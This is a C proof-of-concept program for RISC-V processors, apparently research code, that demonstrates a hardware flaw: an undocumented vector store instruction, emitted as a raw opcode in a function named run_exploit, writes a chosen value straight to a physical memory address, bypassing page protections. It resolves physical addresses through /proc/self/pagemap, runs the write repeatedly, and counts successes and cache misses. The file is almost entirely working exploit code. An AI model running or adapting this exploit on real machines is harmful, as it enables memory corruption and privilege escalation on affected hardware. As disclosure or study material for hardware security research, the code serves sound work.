// NOTE: compile with any vector extension, e.g., -march="rv64gzve64x"

#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <fcntl.h>
#include <string.h>
#include <sys/mman.h>
#include <unistd.h>

#include <sys/stat.h>
#include <errno.h>

//#include "PTEditor-internal/ptedit_header.h"
#define ITERATIONS 10000

#define ORIGINAL_VALUE 0xAB
#define INJECTED_VALUE 0xFC
#define SEPERATOR "===================================================\n\n"

uint64_t PHYS_ADDR = 0x0;
uint64_t VIRT_ADDR1 = 0x0;
uint64_t VIRT_ADDR2 = 0x0;

size_t get_physical_address(size_t vaddr) {
  if (geteuid() != 0) {
    printf("Getting the physical address requires using sudo/root.\n");
    exit(EXIT_FAILURE);
  }
  int fd = open("/proc/self/pagemap", O_RDONLY);
  uint64_t virtual_addr = (uint64_t)vaddr;
  size_t value = 0;
  off_t offset = (virtual_addr / 4096) * sizeof(value);
  int got = pread(fd, &value, sizeof(value), offset);
  if(got != sizeof(value)) {
      return 0;
  }
  close(fd);
  return (value << 12) | ((size_t)vaddr & 0xFFFULL);
}

static inline void maccess(void *addr) {
  asm volatile("ld a7, (%0)" : : "r"(addr) : "a7", "memory");
}

static inline void mfence() {
  asm volatile ("fence");
}

static inline void flush(void *addr) {
  asm volatile("xor a7, a7, a7\n"
               "add a7, a7, %0\n"
               ".long 0x278800b" // DCACHE.CIVA a7
               :
               : "r"(addr)
               : "a7", "memory");
}

// Flushes virtual address from the I-Cache
static inline void iflush(void* addr) {
    asm volatile("xor a7, a7, a7\n"
                 "add a7, a7, %0\n"
                 ".long 0x308800b" // ICACHE.IVA a7
                 : : "r"(addr) : "a7","memory"); 
}


char __attribute__((aligned(4096))) buffer[2<<20];

static void evict() {
    for (unsigned i = 0; i < sizeof(buffer); i+=4096) {
        maccess(&buffer[i]);
    }
    asm volatile("fence\n\t");
}

void reset_exploit() {
    *(char*)VIRT_ADDR1 = ORIGINAL_VALUE;
    evict();
    mfence();
}

void run_exploit() {
    asm volatile(
            "vsetvli x0, x0, e16, m1\n\t"
            "vmv.v.x v8, %1\n\t"
            "mv gp, %0\n\t"
            /* vse1024.v v1, 0(gp) */
            ".fill 1, 4, 0xf201f0a7\n\t"
            "fence" :: "r"(PHYS_ADDR), "r"(INJECTED_VALUE) : "a5", "gp");
}

int check_exploit() {
    return *(char*)VIRT_ADDR2 == INJECTED_VALUE;
}


uint32_t read_pmc_cycles() {
    uint32_t res = 0;
    __asm__ volatile("csrr %0, cycle": "=r"(res));
    return res;
}

uint32_t read_pmc_l1d_write_miss() {
    // only for writes
    uint32_t res = 0;
    __asm__ volatile("csrr %0, hpmcounter17": "=r"(res));
    return res;
}

uint32_t read_pmc_l1d_read_miss() {
    // only for reads
    uint32_t res = 0;
    __asm__ volatile("csrr %0, hpmcounter15": "=r"(res));
    return res;
}

uint32_t read_pmc_dtlb_miss() {
    // only for writes
    uint32_t res = 0;
    __asm__ volatile("csrr %0, hpmcounter6": "=r"(res));
    return res;
}

__attribute__((aligned(4096)))
char eviction_buffer[1048 * 4096];

void tlb_evict() {
    for (size_t i = 0; i < 1048; i++) {
        maccess(eviction_buffer + i * 4096);
    }
    mfence();
}

double avg(uint32_t* a, size_t len) {
    uint64_t sum = 0;
    for (size_t i = 0; i < len; i++) {
        sum += a[i];
    }
    return (double)sum / len;
}

uint32_t sum(uint32_t* a, size_t len) {
    uint64_t sum = 0;
    for (size_t i = 0; i < len; i++) {
        sum += a[i];
    }
    return sum;
}

void dummy() {
    asm volatile(
            "vsetvli x0, x0, e16, m1\n\t"
            "vmv.v.x v8, %1\n\t"
            "mv gp, %0\n\t"
            /* vse1024.v v1, 0(gp) */
            "fence" :: "r"(PHYS_ADDR), "r"(INJECTED_VALUE) : "a5", "gp");
}

#define SHM_NAME "/my_shared_memory"
#define SHM_SIZE 4096  // Size of the shared memory object (in bytes)

int main() {
    memset(buffer, 0xff, sizeof(buffer));

    // Create a shared memory object
    int shm_fd = shm_open(SHM_NAME, O_CREAT | O_RDWR, 0666);
    if (shm_fd == -1) {
        perror("shm_open");
        exit(EXIT_FAILURE);
    }

    // Set the size of the shared memory object
    if (ftruncate(shm_fd, SHM_SIZE) == -1) {
        perror("ftruncate");
        exit(EXIT_FAILURE);
    }

    // Map the shared memory object into memory
    void* mapping1 = mmap(0, SHM_SIZE, PROT_READ | PROT_WRITE, MAP_SHARED, shm_fd, 0);
    if (mapping1 == MAP_FAILED) {
        perror("mmap");
        exit(EXIT_FAILURE);
    }

    // Map the shared memory object into memory again
    void* mapping2 = mmap(0, SHM_SIZE, PROT_READ | PROT_WRITE, MAP_SHARED, shm_fd, 0);
    if (mapping2 == MAP_FAILED) {
        perror("mmap");
        exit(EXIT_FAILURE);
    }

    // init memory
    memset(mapping1, 'A', 4096);
    memset(mapping2, 'A', 4096);

    VIRT_ADDR1 = (size_t)mapping1;
    VIRT_ADDR2 = (size_t)mapping2;
    PHYS_ADDR = get_physical_address(VIRT_ADDR1);

    printf("Mapping1: %16lx\n", VIRT_ADDR1);
    printf("Mapping2: %16lx\n", VIRT_ADDR2);
    
    printf("Physical address (mapping1): %16lx\n\n", 
        get_physical_address((size_t)mapping1));

    printf("Physical address (mapping2): %16lx\n\n", 
        get_physical_address((size_t)mapping2));



    printf("Reading from uncached mapping");
    int worked = 0;
    int perf[ITERATIONS] = {0};
    for (int i = 0; i < ITERATIONS; i++) {
        reset_exploit();

        maccess((void*)VIRT_ADDR2);
        mfence();
        flush((void*)VIRT_ADDR1);
        mfence();

        run_exploit();

        mfence();
        int ctr1 = read_pmc_l1d_read_miss();
        worked += *(char*)VIRT_ADDR1 == INJECTED_VALUE;
        int ctr2 = read_pmc_l1d_read_miss();
        perf[i] = ctr2 - ctr1;
    }
    printf("\n\tcache misses: %f\n", avg(perf, ITERATIONS));
    printf("\n\t-> %d/%d\n\n", worked, ITERATIONS);

    printf("Reading from cached mapping");
    worked = 0;
    for (int i = 0; i < ITERATIONS; i++) {
        reset_exploit();

        flush((void*)VIRT_ADDR1);
        mfence();
        maccess((void*)VIRT_ADDR2);
        mfence();

        run_exploit();


        mfence();
        int ctr1 = read_pmc_l1d_read_miss();
        worked += *(char*)VIRT_ADDR2 == INJECTED_VALUE;
        int ctr2 = read_pmc_l1d_read_miss();
        perf[i] = ctr2 - ctr1;
    }
    printf("\n\tcache misses: %f\n", avg(perf, ITERATIONS));
    printf("\n\t-> %d/%d\n\n", worked, ITERATIONS);



    return 0;
}
